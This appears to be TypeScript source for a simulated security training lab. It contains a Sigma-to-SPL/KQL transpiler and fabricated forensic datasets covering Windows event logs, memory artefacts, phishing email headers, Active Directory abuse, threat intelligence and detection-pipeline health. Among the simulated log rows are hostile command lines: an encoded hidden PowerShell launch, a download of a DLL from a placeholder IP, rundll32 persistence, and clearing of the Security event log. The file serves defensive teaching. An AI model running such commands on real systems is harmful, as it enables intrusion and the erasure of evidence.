// ============================================================
// Academy Labs — Enterprise Platform & Forensics Datasets +
// Executable Sigma -> SPL / KQL Transpiler (SIMULATED).
//
// Adds 7 realistic, noisy multi-event datasets:
//   evtx, memory, eml, ad, misp, opencti, pipeline
// plus 8 realistic VM files under /cases/ for terminal/DFIR labs.
// No verdict/spoiler fields: rows carry evidence (paths, parents,
// protection, warninglists, decay), never the answer as a label.
// ============================================================

import type { LabDataset, LabRow, VmFile } from './engine'

export interface SigmaParsedLike {
  title: string
  logsource?: { product?: string; category?: string; service?: string }
  selections: Record<string, Array<[string, string, string[]]>>
  condition: string
}

// Sigma taxonomy -> Defender/Sentinel column mapping.
// Image is the full image path = DeviceProcessEvents.FolderPath;
// ParentImage = InitiatingProcessFolderPath (NOT FolderPath —
// mapping the child image to the initiating/parent column was the
// old bug). OriginalFileName is the PE original name, which
// Defender does not expose as FileName, so it is left unmapped
// (visible in output) rather than silently mistranslated.
const KQL_FIELD_MAP: Record<string, string> = {
  Image: 'FolderPath',
  ParentImage: 'InitiatingProcessFolderPath',
  CommandLine: 'ProcessCommandLine',
  ParentCommandLine: 'InitiatingProcessCommandLine',
  TargetFilename: 'FolderPath',
  DestinationIp: 'RemoteIP',
  DestinationPort: 'RemotePort',
  EventID: 'EventID',
  Channel: 'Channel',
  User: 'AccountName',
  Host: 'DeviceName',
  Computer: 'DeviceName',
}

function escapeQueryStr(v: string): string {
  return v.replace(/\\/g, '\\\\').replace(/"/g, '\\"')
}

function clauseToSpl(field: string, op: string, values: string[]): string {
  const all = op.endsWith('-all')
  const base = all ? op.slice(0, -4) : op
  const parts = values.map((raw) => {
    const v = escapeQueryStr(raw)
    if (base === 'contains') return `${field}="*${v}*"`
    if (base === 'startswith') return `${field}="${v}*"`
    if (base === 'endswith') return `${field}="*${v}"`
    return `${field}="${v}"`
  })
  if (parts.length <= 1) return parts[0] ?? ''
  return `(${parts.join(all ? ' AND ' : ' OR ')})`
}

function clauseToKql(field: string, op: string, values: string[], kqlTable = 'DeviceProcessEvents'): string {
  const kqlField = kqlTable === 'SecurityEvent' && field === 'User'
    ? 'Account'
    : kqlTable === 'SecurityEvent' && field === 'Host'
      ? 'Computer'
      : kqlTable === 'SigninLogs' && field === 'User'
        ? 'UserPrincipalName'
        : (KQL_FIELD_MAP[field] ?? field)
  const all = op.endsWith('-all')
  const base = all ? op.slice(0, -4) : op
  const parts = values.map((raw) => {
    const v = escapeQueryStr(raw)
    if (base === 'contains') return `${kqlField} contains "${v}"`
    if (base === 'startswith') return `${kqlField} startswith "${v}"`
    if (base === 'endswith') return `${kqlField} endswith "${v}"`
    // Sigma string equality is case-insensitive; KQL == is not,
    // so the faithful translation is =~.
    return `${kqlField} =~ "${v}"`
  })
  if (parts.length <= 1) return parts[0] ?? ''
  return `(${parts.join(all ? ' and ' : ' or ')})`
}

function selectionToQuery(
  fields: Array<[string, string, string[]]>,
  target: 'spl' | 'kql',
  kqlTable = 'DeviceProcessEvents',
): string {
  const clauses = fields
    .map(([f, op, vals]) => (target === 'spl' ? clauseToSpl(f, op, vals) : clauseToKql(f, op, vals, kqlTable)))
    .filter(Boolean)
  return clauses.join(target === 'spl' ? ' ' : ' and ')
}

export function transpileSigma(
  rule: SigmaParsedLike,
  target: 'spl' | 'kql',
): { ok: true; query: string; target: 'spl' | 'kql' } | { ok: false; error: string } {
  const cond = rule.condition.trim()
  const notMatch = /\band\s+not\s+(\w+)/i.exec(cond)
  const mainName = /^(\w+)/.exec(cond)?.[1] ?? 'selection'
  const mainFields = rule.selections[mainName]
  if (!mainFields || !mainFields.length) {
    return { ok: false, error: `Selection "${mainName}" not found in rule.` }
  }

  const prod = rule.logsource?.product?.toLowerCase() ?? 'windows'
  const cat = rule.logsource?.category?.toLowerCase() ?? ''
  const svc = rule.logsource?.service?.toLowerCase() ?? ''
  const splSource = svc === 'security' || svc === 'adcs' || svc === 'system'
    ? 'WinEventLog:Security'
    : cat === 'process_creation' || svc === 'sysmon'
      ? 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
      : svc || cat || 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
  const kqlTable =
    cat === 'network_connection' ? 'DeviceNetworkEvents'
      : cat === 'file_event' ? 'DeviceFileEvents'
        : svc === 'security' || svc === 'adcs' || svc === 'system' ? 'SecurityEvent'
          : svc === 'dns' || cat === 'dns' ? 'DnsEvents'
            : prod === 'azure' || prod === 'entra' ? 'SigninLogs'
              : 'DeviceProcessEvents'

  const mainExpr = selectionToQuery(mainFields, target, kqlTable)
  const filterName = notMatch?.[1]
  const filterFields = filterName ? rule.selections[filterName] : undefined
  const filterExpr = filterFields?.length ? selectionToQuery(filterFields, target, kqlTable) : ''

  if (target === 'spl') {
    const body = filterExpr ? `${mainExpr} NOT (${filterExpr})` : mainExpr
    const splCols = svc === 'security' || svc === 'adcs' || svc === 'system'
      ? '_time host EventCode Account TargetUserName'
      : cat === 'network_connection'
        ? '_time host src_ip dest_ip dest_port Image'
        : '_time host user Image ParentImage CommandLine'
    return {
      ok: true,
      target: 'spl',
      query: `index=${prod === 'windows' ? 'wineventlog' : prod} sourcetype="${splSource}" ${body} | table ${splCols}`,
    }
  }
  const where = filterExpr ? `where (${mainExpr}) and not (${filterExpr})` : `where ${mainExpr}`
  const projectCols =
    kqlTable === 'SecurityEvent' ? 'TimeGenerated, Computer, Account, EventID, Activity'
      : kqlTable === 'DeviceNetworkEvents' ? 'Timestamp, DeviceName, RemoteIP, RemotePort, InitiatingProcessFileName'
        : kqlTable === 'DeviceFileEvents' ? 'Timestamp, DeviceName, AccountName, FolderPath, FileName'
          : kqlTable === 'DnsEvents' ? 'TimeGenerated, Computer, Name, IPAddresses, QueryType'
            : kqlTable === 'SigninLogs' ? 'TimeGenerated, UserPrincipalName, IPAddress, ResultType, AppDisplayName'
              : 'Timestamp, DeviceName, AccountName, FolderPath, ProcessCommandLine'
  return {
    ok: true,
    target: 'kql',
    query: `${kqlTable}\n| ${where}\n| project ${projectCols}`,
  }
}

// ------------------------------------------------------------------
// 1. Windows EVTX (Security / PowerShell Operational / Sysmon)
// ------------------------------------------------------------------
function evtxRows(): LabRow[] {
  return [
    { time: '07:50:11', channel: 'Security', EventID: 4624, logonType: 3, host: 'DC-01', user: 'svc.sccm', srcIp: '10.20.1.15', detail: 'Kerberos network logon from SCCM management server' },
    { time: '07:52:04', channel: 'Security', EventID: 4624, logonType: 2, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '127.0.0.1', detail: 'Interactive morning unlock' },
    { time: '07:55:19', channel: 'Security', EventID: 4688, logonType: 2, host: 'WS-ENG-009', user: 'd.chen', srcIp: '10.20.6.12', detail: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -File C:\\build\\build.ps1' },
    { time: '08:01:02', channel: 'Security', EventID: 4625, logonType: 3, host: 'VPN-GW-01', user: 'svc.backup', srcIp: '203.0.113.77', detail: 'Logon failure status=0xC000006A substatus=0xC000006A' },
    { time: '08:01:14', channel: 'Security', EventID: 4625, logonType: 3, host: 'VPN-GW-01', user: 'svc.backup', srcIp: '203.0.113.77', detail: 'Logon failure status=0xC000006A substatus=0xC000006A' },
    { time: '08:01:28', channel: 'Security', EventID: 4625, logonType: 3, host: 'VPN-GW-01', user: 'm.petrova', srcIp: '203.0.113.77', detail: 'Logon failure status=0xC000006A substatus=0xC000006A' },
    { time: '08:02:09', channel: 'Security', EventID: 4625, logonType: 3, host: 'VPN-GW-01', user: 'j.okafor', srcIp: '203.0.113.77', detail: 'Logon failure status=0xC000006A substatus=0xC000006A' },
    { time: '08:08:40', channel: 'Security', EventID: 4624, logonType: 3, host: 'FS-01', user: 'svc.backup', srcIp: '10.20.1.22', detail: 'Scheduled backup share mount' },
    { time: '08:19:05', channel: 'Security', EventID: 4624, logonType: 10, host: 'VPN-GW-01', user: 'svc.backup', srcIp: '203.0.113.77', detail: 'RemoteInteractive logon accepted after repeated failures' },
    { time: '08:22:18', channel: 'Security', EventID: 4624, logonType: 3, host: 'WS-HR-022', user: 'j.okafor', srcIp: '10.20.5.44', detail: 'Routine SMB access to HR policy share' },
    { time: '08:45:00', channel: 'System', EventID: 7045, logonType: 0, host: 'APP-03', user: 'SYSTEM', srcIp: '10.20.2.33', detail: 'Service=CrowdAgentUpdate ImagePath=C:\\Program Files\\Vendor\\agent.exe' },
    { time: '09:02:11', channel: 'Sysmon', EventID: 1, logonType: 2, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'Parent=WINWORD.EXE Image=powershell.exe CommandLine=-nop -w hidden -enc JABjAD0ATgBlAHcA' },
    { time: '09:02:15', channel: 'PowerShell', EventID: 4104, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'ScriptBlockText=IEX (New-Object Net.WebClient).DownloadFile(http://198.51.100.77/upd.dll)' },
    { time: '09:02:19', channel: 'Sysmon', EventID: 11, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'TargetFilename=C:\\Users\\a.rahman\\AppData\\Local\\Temp\\upd.dll' },
    { time: '09:03:04', channel: 'Security', EventID: 4698, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'TaskName=\\Microsoft\\OfficeTelemetrySync Action=rundll32.exe %TEMP%\\upd.dll,Start' },
    { time: '09:04:12', channel: 'Sysmon', EventID: 10, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'SourceImage=powershell.exe TargetImage=lsass.exe GrantedAccess=0x1010 CallTrace=unknown' },
    { time: '09:04:40', channel: 'Sysmon', EventID: 3, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'Image=rundll32.exe DestinationIp=198.51.100.77 DestinationPort=443' },
    { time: '09:06:01', channel: 'Security', EventID: 4688, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'Process=C:\\Windows\\System32\\wevtutil.exe CommandLine=cl Security' },
    { time: '09:06:02', channel: 'Security', EventID: 1102, logonType: 0, host: 'WS-FIN-014', user: 'a.rahman', srcIp: '10.20.4.31', detail: 'Audit log was cleared by user=a.rahman subjectLogonId=0x8f22a' },
    { time: '09:10:00', channel: 'Security', EventID: 4624, logonType: 3, host: 'SRV-SQL-01', user: 'svc.etl', srcIp: '10.20.3.18', detail: 'Scheduled ETL pipeline service logon' },
  ]
}

// ------------------------------------------------------------------
// 2. Volatility3 Memory Forensics (pslist / malfind / netscan / cmdline)
// ------------------------------------------------------------------
function memoryRows(): LabRow[] {
  return [
    { plugin: 'pslist', pid: 4, ppid: 0, name: 'System', path: 'ntoskrnl.exe', protection: 'PAGE_READONLY', netState: 'none' },
    { plugin: 'pslist', pid: 412, ppid: 4, name: 'smss.exe', path: 'C:\\Windows\\System32\\smss.exe', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 644, ppid: 560, name: 'wininit.exe', path: 'C:\\Windows\\System32\\wininit.exe', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 720, ppid: 644, name: 'services.exe', path: 'C:\\Windows\\System32\\services.exe', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 744, ppid: 644, name: 'lsass.exe', path: 'C:\\Windows\\System32\\lsass.exe', protection: 'PAGE_EXECUTE_READ', netState: 'LISTENING:49664' },
    { plugin: 'pslist', pid: 880, ppid: 720, name: 'svchost.exe', path: 'C:\\Windows\\System32\\svchost.exe', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 1412, ppid: 720, name: 'MsMpEng.exe', path: 'C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 4100, ppid: 3980, name: 'explorer.exe', path: 'C:\\Windows\\explorer.exe', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 4820, ppid: 4100, name: 'chrome.exe', path: 'C:\\Program Files\\Google\\Chrome\\chrome.exe', protection: 'PAGE_EXECUTE_READ', netState: 'ESTAB:142.250.185.78:443' },
    { plugin: 'pslist', pid: 5004, ppid: 4100, name: 'Teams.exe', path: 'C:\\Users\\a.rahman\\AppData\\Local\\Microsoft\\Teams\\Teams.exe', protection: 'PAGE_EXECUTE_READ', netState: 'ESTAB:52.113.194.132:443' },
    { plugin: 'pslist', pid: 5120, ppid: 4100, name: 'WINWORD.EXE', path: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', protection: 'PAGE_EXECUTE_READ', netState: 'none' },
    { plugin: 'pslist', pid: 6124, ppid: 5120, name: 'powershell.exe', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', protection: 'PAGE_EXECUTE_READWRITE', netState: 'none' },
    { plugin: 'pslist', pid: 6201, ppid: 6124, name: 'rundll32.exe', path: 'C:\\Windows\\System32\\rundll32.exe', protection: 'PAGE_EXECUTE_READWRITE', netState: 'ESTAB:198.51.100.77:443' },
    { plugin: 'pslist', pid: 6390, ppid: 4100, name: 'svchost.exe', path: 'C:\\Users\\a.rahman\\AppData\\Local\\Temp\\svchost.exe', protection: 'PAGE_EXECUTE_READWRITE', netState: 'ESTAB:198.51.100.77:8443' },
    { plugin: 'malfind', pid: 6201, ppid: 6124, name: 'rundll32.exe', path: 'vad:0x0000024a10000000', protection: 'PAGE_EXECUTE_READWRITE', netState: 'MZ_HEADER_UNBACKED' },
    { plugin: 'malfind', pid: 6390, ppid: 4100, name: 'svchost.exe', path: 'vad:0x0000018c22000000', protection: 'PAGE_EXECUTE_READWRITE', netState: 'SHELLCODE_STUB' },
    { plugin: 'cmdline', pid: 6201, ppid: 6124, name: 'rundll32.exe', path: 'rundll32.exe C:\\Users\\a.rahman\\AppData\\Local\\Temp\\upd.dll,Start', protection: 'n/a', netState: 'none' },
    { plugin: 'netscan', pid: 6390, ppid: 4100, name: 'svchost.exe', path: 'TCPv4', protection: 'n/a', netState: 'ESTABLISHED 10.20.4.31:51422 -> 198.51.100.77:8443' },
  ]
}

// ------------------------------------------------------------------
// 3. RFC 5322 Email Forensics (.eml headers + auth + attachments)
// ------------------------------------------------------------------
function emlRows(): LabRow[] {
  return [
    { time: '08:04:11', from: 'newsletter@vendor-news.example', returnPath: 'bounce@vendor-news.example', replyTo: 'newsletter@vendor-news.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'none', urlHost: 'vendor-news.example', subject: 'Monthly Product Digest', hops: 3 },
    { time: '08:11:42', from: 'billing@cloud-host.example', returnPath: 'bounces@cloud-host.example', replyTo: 'billing@cloud-host.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'statement.pdf', urlHost: 'portal.cloud-host.example', subject: 'January Invoice #44812', hops: 3 },
    { time: '08:18:05', from: 'hr@corp.example', returnPath: 'hr@corp.example', replyTo: 'hr@corp.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'benefits.pdf', urlHost: 'intranet.corp.example', subject: 'Open Enrollment Reminder', hops: 2 },
    { time: '08:25:33', from: 'payroll@payroll-verify.example', returnPath: 'mailer@mx-bulk.example', replyTo: 'helpdesk@payroll-verify.example', spf: 'softfail', dkim: 'none', dmarc: 'fail', attachment: 'none', urlHost: 'payroll-verify.example', subject: 'Urgent: Verify Direct Deposit Before 5 PM', hops: 4 },
    { time: '08:30:19', from: 'it-admin@corp-support.example', returnPath: 'relay@vps-198-51-100.example', replyTo: 'reset@corp-support.example', spf: 'fail', dkim: 'fail', dmarc: 'fail', attachment: 'voicemail_qr.png', urlHost: 'login-mfa.corp-support.example', subject: 'Action Required: MFA Re-enrollment QR Code', hops: 5 },
    { time: '08:42:08', from: 'cfo-office@corp.example', returnPath: 'bounce@external-mail.example', replyTo: 'urgent-wire@quickmail.example', spf: 'fail', dkim: 'none', dmarc: 'fail', attachment: 'none', urlHost: 'none', subject: 'Re: Confidential Vendor Wire Approval', hops: 4 },
    { time: '08:50:12', from: 'security-alerts@github.example', returnPath: 'noreply@github.example', replyTo: 'noreply@github.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'none', urlHost: 'github.example', subject: 'Dependabot alert summary', hops: 2 },
    { time: '08:58:49', from: 'invoices@supplier-eu.example', returnPath: 'invoices@supplier-eu.example', replyTo: 'accounts@supplier-eu.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'invoice_2027.html', urlHost: 'cdn-drop.example', subject: 'Remittance Advice Enclosed (HTML)', hops: 4 },
    { time: '09:00:55', from: 'ap@corp-invoices.example', returnPath: 'ap@corp-invoices.example', replyTo: 'ap@corp-invoices.example', spf: 'pass', dkim: 'none', dmarc: 'fail', attachment: 'invoice.docm', urlHost: '198.51.100.77', subject: 'Overdue Invoice Q4 — Immediate Review', hops: 4 },
    { time: '09:14:20', from: 'training@lms.corp.example', returnPath: 'lms@corp.example', replyTo: 'training@corp.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'none', urlHost: 'lms.corp.example', subject: 'Quarterly Phishing Awareness Course', hops: 2 },
    { time: '09:22:07', from: 'calendar@partner.example', returnPath: 'calendar@partner.example', replyTo: 'calendar@partner.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'invite.ics', urlHost: 'meet.partner.example', subject: 'Architecture Sync - Tuesday', hops: 3 },
    { time: '09:35:18', from: 'ops@monitoring.corp.example', returnPath: 'ops@monitoring.corp.example', replyTo: 'ops@monitoring.corp.example', spf: 'pass', dkim: 'pass', dmarc: 'pass', attachment: 'none', urlHost: 'grafana.corp.example', subject: 'Resolved: High CPU on APP-02', hops: 2 },
  ]
}

// ------------------------------------------------------------------
// 4. Active Directory (Kerberos 4769 / DCSync 4662 / ADCS 4887 / GPO 5136)
// ------------------------------------------------------------------
function adRows(): LabRow[] {
  return [
    { time: '08:05:10', EventID: 4769, account: 'app_web$', target: 'HTTP/intranet.corp.example', encType: '0x12', srcIp: '10.20.2.10', right: 'n/a', note: 'Routine AES256 service ticket' },
    { time: '08:12:40', EventID: 4769, account: 'd.chen', target: 'CIFS/fs-01.corp.example', encType: '0x12', srcIp: '10.20.6.12', right: 'n/a', note: 'Routine AES256 file share ticket' },
    { time: '08:19:55', EventID: 4769, account: 'm.petrova', target: 'HTTP/portal.corp.example', encType: '0x12', srcIp: '10.20.4.18', right: 'n/a', note: 'Routine AES256 web ticket' },
    { time: '08:31:02', EventID: 4662, account: 'DC-02$', target: 'DC=corp,DC=example', encType: 'n/a', srcIp: '10.20.1.12', right: '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2', note: 'Authorized DC replication partner' },
    { time: '08:31:03', EventID: 4662, account: 'DC-02$', target: 'DC=corp,DC=example', encType: 'n/a', srcIp: '10.20.1.12', right: '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2', note: 'Authorized DC replication partner' },
    { time: '09:12:01', EventID: 4769, account: 'j.mensah', target: 'MSSQLSvc/sql-fin-01.corp.example:1433', encType: '0x17', srcIp: '10.20.4.88', right: 'n/a', note: 'RC4-HMAC TGS request' },
    { time: '09:12:02', EventID: 4769, account: 'j.mensah', target: 'MSSQLSvc/sql-hr-02.corp.example:1433', encType: '0x17', srcIp: '10.20.4.88', right: 'n/a', note: 'RC4-HMAC TGS request' },
    { time: '09:12:02', EventID: 4769, account: 'j.mensah', target: 'HTTP/ci-deploy.corp.example', encType: '0x17', srcIp: '10.20.4.88', right: 'n/a', note: 'RC4-HMAC TGS request' },
    { time: '09:12:03', EventID: 4769, account: 'j.mensah', target: 'TERMSRV/bak-01.corp.example', encType: '0x17', srcIp: '10.20.4.88', right: 'n/a', note: 'RC4-HMAC TGS request' },
    { time: '09:12:04', EventID: 4769, account: 'j.mensah', target: 'LDAP/ldap-proxy.corp.example', encType: '0x17', srcIp: '10.20.4.88', right: 'n/a', note: 'RC4-HMAC TGS request' },
    { time: '09:12:05', EventID: 4769, account: 'j.mensah', target: 'CIFS/vault-01.corp.example', encType: '0x17', srcIp: '10.20.4.88', right: 'n/a', note: 'RC4-HMAC TGS request' },
    { time: '09:18:22', EventID: 4662, account: 'svc.sql_fin', target: 'DC=corp,DC=example', encType: 'n/a', srcIp: '10.20.4.88', right: '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2', note: 'DS-Replication-Get-Changes-All from workstation' },
    { time: '09:20:44', EventID: 4887, account: 'j.mensah', target: 'Template=CorpUserAuth-Legacy SAN=upn:da.admin@corp.example', encType: 'n/a', srcIp: '10.20.4.88', right: 'ENROLLEE_SUPPLIES_SUBJECT', note: 'Certificate issued with mismatched SAN' },
    { time: '09:21:11', EventID: 4768, account: 'da.admin', target: 'krbtgt', encType: '0x12', srcIp: '10.20.4.88', right: 'PKINIT', note: 'TGT obtained via issued cert thumbprint' },
    { time: '09:24:05', EventID: 5136, account: 'da.admin', target: 'CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies', encType: 'n/a', srcIp: '10.20.4.88', right: 'gPCMachineExtensionNames', note: 'Default Domain Policy modified from WS' },
    { time: '09:30:10', EventID: 4769, account: 'k.patel', target: 'HTTP/jira.corp.example', encType: '0x12', srcIp: '10.20.5.14', right: 'n/a', note: 'Routine AES256 ticket' },
  ]
}

// ------------------------------------------------------------------
// 5. MISP Threat Intelligence Platform (warninglists, decay, to_ids)
// ------------------------------------------------------------------
function mispRows(): LabRow[] {
  return [
    { eventId: 'MISP-4012', type: 'ip-dst', value: '8.8.8.8', toIds: 'true', warninglist: 'public-dns-resolvers', decayScore: 12, confidence: 35, tlp: 'TLP:WHITE', tag: 'partner-feed' },
    { eventId: 'MISP-4012', type: 'ip-dst', value: '10.20.4.31', toIds: 'true', warninglist: 'rfc1918-private', decayScore: 8, confidence: 20, tlp: 'TLP:AMBER', tag: 'internal-case' },
    { eventId: 'MISP-4015', type: 'domain', value: 'cdn.cloudflare.example', toIds: 'true', warninglist: 'top-cdn-domains', decayScore: 18, confidence: 40, tlp: 'TLP:GREEN', tag: 'partner-feed' },
    { eventId: 'MISP-4018', type: 'ip-dst', value: '198.51.100.77', toIds: 'true', warninglist: 'none', decayScore: 91, confidence: 90, tlp: 'TLP:AMBER', tag: 'internal-ir' },
    { eventId: 'MISP-4018', type: 'domain', value: 'tunnel.example.net', toIds: 'true', warninglist: 'none', decayScore: 87, confidence: 85, tlp: 'TLP:AMBER', tag: 'internal-ir' },
    { eventId: 'MISP-4018', type: 'sha256', value: '9f2ca41b0000000000000000000000000000000000000000000000000000beef', toIds: 'true', warninglist: 'none', decayScore: 96, confidence: 95, tlp: 'TLP:AMBER', tag: 'sandbox' },
    { eventId: 'MISP-4020', type: 'domain', value: 'payroll-verify.example', toIds: 'true', warninglist: 'none', decayScore: 82, confidence: 80, tlp: 'TLP:GREEN', tag: 'email-gateway' },
    { eventId: 'MISP-4022', type: 'ip-dst', value: '192.0.2.200', toIds: 'true', warninglist: 'none', decayScore: 14, confidence: 40, tlp: 'TLP:GREEN', tag: 'partner-feed' },
    { eventId: 'MISP-4024', type: 'domain', value: 'old-c2.example.net', toIds: 'false', warninglist: 'sinkhole-list', decayScore: 9, confidence: 30, tlp: 'TLP:CLEAR', tag: 'partner-feed' },
    { eventId: 'MISP-4026', type: 'ip-dst', value: '203.0.113.201', toIds: 'true', warninglist: 'none', decayScore: 88, confidence: 88, tlp: 'TLP:AMBER', tag: 'identity-risk' },
    { eventId: 'MISP-4028', type: 'url', value: 'https://login-mfa.corp-support.example/qr', toIds: 'true', warninglist: 'none', decayScore: 84, confidence: 82, tlp: 'TLP:GREEN', tag: 'email-gateway' },
    { eventId: 'MISP-4030', type: 'sha256', value: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855', toIds: 'true', warninglist: 'empty-file-hash', decayScore: 0, confidence: 10, tlp: 'TLP:CLEAR', tag: 'partner-feed' },
  ]
}

// ------------------------------------------------------------------
// 6. OpenCTI STIX 2.1 Knowledge Graph
// ------------------------------------------------------------------
function openctiRows(): LabRow[] {
  return [
    { stixType: 'intrusion-set', name: 'TEMP-FIN-09', relation: 'uses', target: 'T1566.001 Spearphishing Attachment', confidence: 80, revoked: 'false', tlp: 'TLP:AMBER', source: 'internal-ir' },
    { stixType: 'intrusion-set', name: 'TEMP-FIN-09', relation: 'uses', target: 'T1059.001 PowerShell', confidence: 90, revoked: 'false', tlp: 'TLP:AMBER', source: 'internal-ir' },
    { stixType: 'intrusion-set', name: 'TEMP-FIN-09', relation: 'uses', target: 'T1218.011 Rundll32', confidence: 85, revoked: 'false', tlp: 'TLP:AMBER', source: 'internal-ir' },
    { stixType: 'intrusion-set', name: 'TEMP-FIN-09', relation: 'uses', target: 'T1048.003 DNS Tunnel Exfiltration', confidence: 88, revoked: 'false', tlp: 'TLP:AMBER', source: 'internal-ir' },
    { stixType: 'malware', name: 'UpdLoader', relation: 'communicates-with', target: '198.51.100.77', confidence: 92, revoked: 'false', tlp: 'TLP:AMBER', source: 'sandbox-cape' },
    { stixType: 'malware', name: 'UpdLoader', relation: 'communicates-with', target: 'tunnel.example.net', confidence: 90, revoked: 'false', tlp: 'TLP:AMBER', source: 'zeek-dns' },
    { stixType: 'indicator', name: 'ipv4:198.51.100.77', relation: 'indicates', target: 'UpdLoader', confidence: 92, revoked: 'false', tlp: 'TLP:AMBER', source: 'internal-ir' },
    { stixType: 'indicator', name: 'ipv4:192.0.2.200', relation: 'indicates', target: 'OldScanner', confidence: 35, revoked: 'true', tlp: 'TLP:GREEN', source: 'partner-feed' },
    { stixType: 'indicator', name: 'domain:payroll-verify.example', relation: 'indicates', target: 'PhishKit-Pay', confidence: 84, revoked: 'false', tlp: 'TLP:GREEN', source: 'email-gw' },
    { stixType: 'campaign', name: 'Q1-Finance-Lure', relation: 'attributed-to', target: 'TEMP-FIN-09', confidence: 65, revoked: 'false', tlp: 'TLP:AMBER', source: 'analyst-assessment' },
    { stixType: 'campaign', name: 'Q1-Finance-Lure', relation: 'targets', target: 'Financial Services', confidence: 88, revoked: 'false', tlp: 'TLP:GREEN', source: 'internal-ir' },
    { stixType: 'threat-actor', name: 'Unverified-APT-X', relation: 'attributed-to', target: 'Q1-Finance-Lure', confidence: 20, revoked: 'true', tlp: 'TLP:WHITE', source: 'blog-rumor' },
  ]
}

// ------------------------------------------------------------------
// 7. Detection-as-Code Pipeline & Tenant Ingestion Health
// ------------------------------------------------------------------
function pipelineRows(): LabRow[] {
  return [
    { component: 'sigma-enc-ps', kind: 'rule-ci', status: 'pass', tpHits: 1, fpHits: 0, epsPerMin: 0, lagMin: 0, note: 'All 12 regression fixtures passed' },
    { component: 'sigma-certutil', kind: 'rule-ci', status: 'pass', tpHits: 1, fpHits: 0, epsPerMin: 0, lagMin: 0, note: 'All 8 regression fixtures passed' },
    { component: 'sigma-ps-all', kind: 'rule-ci', status: 'fail', tpHits: 1, fpHits: 42, epsPerMin: 0, lagMin: 0, note: 'Over-broad rule hit CI build scripts (FP gate breached)' },
    { component: 'sigma-dns-any', kind: 'rule-ci', status: 'fail', tpHits: 4, fpHits: 810, epsPerMin: 0, lagMin: 0, note: 'Missing query length & entropy threshold' },
    { component: 'sigma-adcs-esc1', kind: 'rule-ci', status: 'pass', tpHits: 1, fpHits: 0, epsPerMin: 0, lagMin: 0, note: 'Matches 4887 with ENROLLEE_SUPPLIES_SUBJECT' },
    { component: 'SigninLogs', kind: 'connector', status: 'healthy', tpHits: 0, fpHits: 0, epsPerMin: 1840, lagMin: 2, note: 'Normal ingestion SLA (<5m)' },
    { component: 'DeviceProcessEvents', kind: 'connector', status: 'healthy', tpHits: 0, fpHits: 0, epsPerMin: 9420, lagMin: 1, note: 'Normal ingestion SLA (<5m)' },
    { component: 'AzureActivity', kind: 'connector', status: 'healthy', tpHits: 0, fpHits: 0, epsPerMin: 410, lagMin: 3, note: 'Normal ingestion SLA (<5m)' },
    { component: 'OfficeActivity', kind: 'connector', status: 'degraded', tpHits: 0, fpHits: 0, epsPerMin: 12, lagMin: 47, note: 'Throttled OAuth token refresh delayed inbox events' },
    { component: 'SecurityEvent-DC', kind: 'connector', status: 'silent', tpHits: 0, fpHits: 0, epsPerMin: 0, lagMin: 195, note: 'AMA agent stopped on DC-02 after patch window' },
    { component: 'CloudTrail-Prod', kind: 'connector', status: 'silent', tpHits: 0, fpHits: 0, epsPerMin: 0, lagMin: 310, note: 'IAM role assumption failed — ExternalId mismatch' },
    { component: 'schema-drift-check', kind: 'rule-ci', status: 'fail', tpHits: 0, fpHits: 0, epsPerMin: 0, lagMin: 0, note: 'KQL rule references renamed column UserIpAddress instead of IPAddress' },
  ]
}

// KQL table naming, consistently: real Sentinel/Defender tables
// where one exists (SecurityEvent for Windows EVTX/AD security
// events, EmailEvents for Defender email), honest Sentinel
// custom-log names (*_CL) where no native table exists (memory
// forensics, MISP, OpenCTI, detection pipeline). Legacy short
// names stay accepted as aliases so saved drafts keep running;
// SPL index= keeps the short dataset id.
export const ENTERPRISE_DATASETS: Record<string, LabDataset> = {
  evtx: { id: 'evtx', label: 'Windows EVTX (Security/Sysmon/PS 4104, simulated)', table: 'SecurityEvent', aliases: ['evtx'], schemaNote: 'Real Sentinel table: SecurityEvent.', rows: evtxRows() },
  memory: { id: 'memory', label: 'Volatility3 Memory Dump (pslist/malfind/netscan, simulated)', table: 'MemoryForensics_CL', aliases: ['memory'], schemaNote: 'No native Sentinel memory-forensics table: custom log MemoryForensics_CL.', rows: memoryRows() },
